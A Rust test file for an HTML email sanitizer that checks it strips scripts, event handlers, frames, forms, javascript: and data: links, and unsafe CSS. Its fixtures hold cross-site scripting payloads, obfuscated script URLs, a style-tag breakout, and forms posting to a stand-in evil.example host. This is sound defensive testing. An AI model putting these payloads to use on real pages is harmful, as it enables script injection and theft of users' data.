use super::*;

/// `html` set in an element of class `page`, no picture of its own among what it shows.
fn page(html: &str) -> Enclosed {
    enclosed(html, "page", &HashSet::new(), |_| None).expect("a page read whole")
}

/// The whole of what `html` is made, its sheets and its page, every picture of its own at the `cid:`
/// address that names it.
fn written(html: &str) -> String {
    let page = enclosed(html, "page", &HashSet::new(), |id| Some(format!("cid:{id}"))).expect("a page read whole");
    format!("{}{}", page.sheets.concat(), page.page)
}

#[track_caller]
fn assert_left_out(written: &str, parts: &[&str]) {
    let lower = written.to_ascii_lowercase();
    for part in parts {
        assert!(!lower.contains(part), "{part:?} left in {written}");
    }
}

#[test]
fn what_would_run_embed_or_play_is_left_out() {
    let page = written(
        r#"<body onload="steal()"><p onclick="steal()" onmouseover="steal()">Hello</p>
        <script>steal()</script><noscript>Turn on scripts</noscript><template><p>later</p></template>
        <iframe src="https://evil.example" srcdoc="<script>steal()</script>"></iframe>
        <object data="https://evil.example/x.swf"><param name="a" value="b"></object><embed src="x.swf">
        <svg onload="steal()"><script>steal()</script><foreignObject><p>inside</p></foreignObject>
        <use href="https://evil.example/s.svg#a"/></svg><math><mi>x</mi></math>
        <video autoplay src="https://evil.example/v.mp4"></video><audio autoplay src="a.mp3"></audio>
        <canvas></canvas><img src="cid:logo" onerror="steal()" width="20" srcset="https://evil.example/2x.png 2x">
        <frameset><frame src="https://evil.example"></frameset><dialog open>Sign in again</dialog></body>"#,
    );
    assert_left_out(
        &page,
        &[
            "steal",
            "<script",
            "scripts",
            "later",
            "<iframe",
            "srcdoc",
            "evil.example",
            "<object",
            "<param",
            "<embed",
            "<svg",
            "inside",
            "<math",
            "<video",
            "<audio",
            "autoplay",
            "<canvas",
            "srcset",
            "<frame",
            "<dialog",
            "sign in again",
            "onload",
            "onclick",
            "onmouseover",
            "onerror",
        ],
    );
    assert!(page.contains("<p>Hello</p>"), "{page}");
    assert!(page.contains(r#"<img src="cid:logo" width="20">"#), "{page}");
}

#[test]
fn links_lead_where_their_sender_wrote_but_to_nothing_that_runs() {
    let page = written(
        r##"<a href="javascript:steal()">a</a><a href="JaVa&#x09;ScRiPt:steal()">b</a><a href="vbscript:x">c</a>
        <a href="data:text/html,<script>steal()</script>">d</a><a href="/relative">e</a><a href="#top">f</a>
        <a href="https://shop.example/order?id=1&amp;n=2" target="_blank" rel="opener">g</a>
        <a href="mailto:help@shop.example">h</a><a href="tel:+66 2 123 4567">i</a>"##,
    );
    assert_left_out(&page, &["javascript", "script:", "vbscript", "data:", "opener"]);
    for kept in [
        "<a>a</a><a>b</a><a>c</a>",
        "<a>d</a>",
        r##"<a href="/relative">e</a><a href="#top">f</a>"##,
        r#"<a href="https://shop.example/order?id=1&amp;n=2" target="_blank">g</a>"#,
        r#"<a href="mailto:help@shop.example">h</a><a href="tel:+66 2 123 4567">i</a>"#,
    ] {
        assert!(page.contains(kept), "{kept} in {page}");
    }
}

#[test]
fn the_pages_head_says_nothing_but_its_styles() {
    let page = page(
        r#"<html><head><title>Phish</title><base href="https://evil.example/"><meta http-equiv="refresh"
        content="0;url=https://evil.example"><link rel="stylesheet" href="https://evil.example/a.css">
        <link rel="preload" href="https://evil.example/b.png"><link rel="prefetch" href="https://evil.example/c">
        <style>p { color: #333 }</style></head><body><p>Hi</p><meta http-equiv="refresh" content="0"></body></html>"#,
    );
    assert_eq!(page.sheets, [".page p { color: #333 }\n"]);
    assert_eq!(page.page, r#"<div class="page"><div><p>Hi</p></div></div>"#);
}

#[test]
fn a_sheet_keeps_its_style_and_media_rules_and_what_only_styles_in_them() {
    let page = written(
        r#"<style>
        @import url(https://evil.example/a.css);
        @font-face { font-family: Brand; src: url(https://evil.example/b.woff2) }
        @keyframes pulse { from { opacity: 0 } to { opacity: 1 } }
        @supports (display: grid) { .g { display: grid } }
        /* the button */ .btn, a.btn:hover { color: #fff; background: #f80; border-radius: 4px }
        @media screen and (max-width: 600px) { .col { width: 100% !important; display: block } }
        .x { behavior: url(x.htc); -moz-binding: url(x.xml#y); width: expression(alert(1)); color: red }
        .y { position: fixed; top: 0 } .s { position: sticky } .r { position: relative; left: 2px }
        .z { background-image: image-set("a.png" 1x); background: -webkit-image-set(url(a.png) 1x) }
        .t { background: url(https://shop.example/paper.gif) }
        .v { --brand: #f80; color: var(--brand) }
        .u { font-family: "Segoe UI", Roboto, sans-serif; cursor: url(https://evil.example/c.cur), auto }
        .w { content: "\"}</style><script>steal()</script>"; color: blue }
        </style>"#,
    );
    assert_left_out(
        &page,
        &[
            "@import",
            "font-face",
            "brand;",
            "keyframes",
            "behavior",
            "binding",
            "expression",
            "position",
            "image-set",
            "evil",
            "\\",
            "/*",
            "cursor",
            // The page's `</style>` ends its sheet, for a browser as for this reader: what follows is
            // the page's body, its script left out.
            "<script",
            "steal",
        ],
    );
    for kept in [
        "@supports (display: grid) {\n.page .g { display: grid }\n}\n",
        ".page .btn, .page a.btn:hover { color: #fff; background: #f80; border-radius: 4px }\n",
        "@media screen and (max-width: 600px) {\n.page .col { width: 100% !important; display: block }\n}\n",
        ".page .x { color: red }\n",
        ".page .y { top: 0 }\n",
        ".page .r { left: 2px }\n",
        ".page .t { background: url(\"https://shop.example/paper.gif\") }\n",
        ".page .v { --brand: #f80; color: var(--brand) }\n",
        ".page .u { font-family: \"Segoe UI\", Roboto, sans-serif }\n",
    ] {
        assert!(page.contains(kept), "{kept:?} in {page}");
    }
}

#[test]
fn what_a_browser_could_read_otherwise_is_left_out_and_the_rest_kept_as_read() {
    let picture = r#"url("https://shop.example/a")"#;
    for (sheet, kept) in [
        (
            r#"a[title="x\"] { color: red } b { background: url(https://shop.example/a) }"#,
            format!(".page b {{ background: {picture} }}\n"),
        ),
        ("p { color: red; background: url(https://shop.example/a }", ".page p { color: red }\n".to_owned()),
        (
            "p { color: (red; } q { background: url(https://shop.example/a) }",
            format!(".page q {{ background: {picture} }}\n"),
        ),
        ("p { content: 'a\nb'; color: red }", ".page p { color: red }\n".to_owned()),
        ("p<q { color: red }", String::new()),
        ("p { color: red } @media (a<b) { p { color: blue } }", ".page p { color: red }\n".to_owned()),
        ("p { background: url(cid:a), url( ) }", String::new()),
        (r"p { background: url(cid:a) \ }", String::new()),
    ] {
        assert_eq!(page(&format!("<style>{sheet}</style>")).sheets.concat(), kept, "{sheet}");
    }
}

#[test]
fn a_style_attribute_keeps_what_only_styles() {
    let page = written(
        r#"<div style="color: red; background: url(cid:logo) no-repeat; behavior: url(x); width: expression(1);
        /* note */ padding: 4px !important; position: fixed; x&quot;y: 1">Hi</div><p style="behavior: url(x)">Bye</p>"#,
    );
    let kept = r#"style="color: red; background: url(&quot;cid:logo&quot;) no-repeat; padding: 4px !important""#;
    assert_eq!(page, format!("<div {kept}>Hi</div><p>Bye</p>"), "an attribute that keeps nothing is left out");
}

#[test]
fn forms_show_their_words_but_take_nothing_in() {
    let page = written(
        r#"<form action="https://evil.example/collect" method="post"><label for="n">Name</label>
        <input id="n" name="q" value="secret"><button formaction="https://evil.example">Send</button>
        <select><option>One</option></select><textarea>typed</textarea><output>out</output></form>"#,
    );
    assert_left_out(
        &page,
        &["<form", "action", "evil", "<input", "secret", "<select", "one", "<textarea", "typed", "out<"],
    );
    assert!(page.contains("Name") && page.contains("Send"), "{page}");
}

#[test]
fn elements_known_only_to_others_keep_what_they_hold() {
    let page = written(
        "<p>A<o:p>&nbsp;</o:p></p><custom-card>Card</custom-card><details><summary>More</summary>Detail</details>\
         <picture><source srcset=\"https://evil.example/w.webp\"><img src=\"cid:pic\"></picture><center>Mid</center>",
    );
    assert_left_out(&page, &["<o:p", "<custom-card", "<details", "<summary", "<picture", "<source", "evil"]);
    for kept in ["Card", "More", "Detail", r#"<img src="cid:pic">"#, "<center>Mid</center>"] {
        assert!(page.contains(kept), "{kept} in {page}");
    }
}

#[test]
fn text_and_values_are_written_as_their_characters() {
    let page = written(
        r#"<p title="say &quot;hi&quot; &amp; <go>">1 &lt; 2 &amp;&amp; <b>3 &gt; 2</b></p><pre>

two lines</pre><table><tr><td colspan="2" aria-label="Total" data-track="x">฿1,200</td></tr></table>"#,
    );
    assert!(
        page.contains(r#"<p title="say &quot;hi&quot; &amp; &lt;go&gt;">1 &lt; 2 &amp;&amp; <b>3 &gt; 2</b></p>"#),
        "{page}"
    );
    assert!(page.contains("<pre>\n\ntwo lines</pre>"), "the blank line under its start stays: {page}");
    assert!(page.contains(r#"<td colspan="2" aria-label="Total">฿1,200</td>"#), "{page}");
}

#[test]
fn a_page_however_crafted_is_written_in_time_with_its_length() {
    let pictures: String = (0..20_000).map(|n| format!("url(cid:p{n}) ")).collect();
    let page = written(&format!("<style>p {{ background: {pictures} }}</style><p>Hi</p>"));
    assert_eq!(page.matches("url(\"cid:p").count(), 20_000);
    let open = format!("<style>{}</style><p>Hi</p>", "@media screen { p { color: (".repeat(20_000));
    assert_eq!(written(&open), "<p>Hi</p>");
    let deep = "<div><span>".repeat(20_000);
    assert_eq!(enclosed(&deep, "page", &HashSet::new(), |_| None), None, "read only as deep as a browser reads");
}

#[test]
fn a_page_says_of_itself_what_its_elements_said_it_with() {
    let body = "<body text=333333 bgcolor='#EEF' background=https://x.example/a.png link=red onload=evil() \
                class=mail style='padding: 8px; color: teal'>Hi</body>";
    assert_eq!(
        page(body).page,
        "<div class=\"mail\" style=\"color: rgb(51, 51, 51); background-color: rgb(238, 238, 255); \
         background-image: url(&quot;https://x.example/a.png&quot;); padding: 8px; color: teal\">Hi</div>"
    );
    assert_eq!(page("<html lang=th class=no-js><body>Hi").page, "<div lang=\"th\" class=\"no-js\">Hi</div>");
}

#[test]
fn a_page_with_styles_is_in_elements_that_stand_for_its_own() {
    let styled = page("<html class=x dir=rtl><style>body.mail > p { color: red }</style><body class=mail><p>Hi");
    assert_eq!(styled.sheets, [".page > div.mail > p { color: red }\n"]);
    assert_eq!(styled.page, "<div class=\"page\" dir=\"rtl\"><div class=\"mail\"><p>Hi</p></div></div>");
}

#[test]
fn a_picture_that_goes_without_goes_from_its_styles_too() {
    let html = "<style>td { background: url(cid:a) red; color: blue }</style><img src=cid:a><table background=cid:a>";
    let enclosed = page(html);
    assert_eq!(enclosed.sheets, [".page td { color: blue }\n"]);
    assert_eq!(enclosed.page, "<div class=\"page\"><div><table></table></div></div>");
}

#[test]
fn what_an_element_shows_where_it_cannot_play_stays() {
    let html = "<video controls><source src=a.mp4><a href=https://x.example>Watch</a></video><iframe src=x>no</iframe>";
    assert_eq!(page(html).page, "<a href=\"https://x.example\">Watch</a>");
}

#[test]
fn an_address_runs_however_its_scheme_is_written() {
    for address in ["javascript:x", " JavaScript:x", "java\nscript:x", "\u{1}vbscript :x"] {
        assert!(runs(address), "{address:?}");
    }
    for address in ["https://javascript:80/", "javascripts:x", "/javascript", "mailto:a@b.example", ""] {
        assert!(!runs(address), "{address:?}");
    }
}
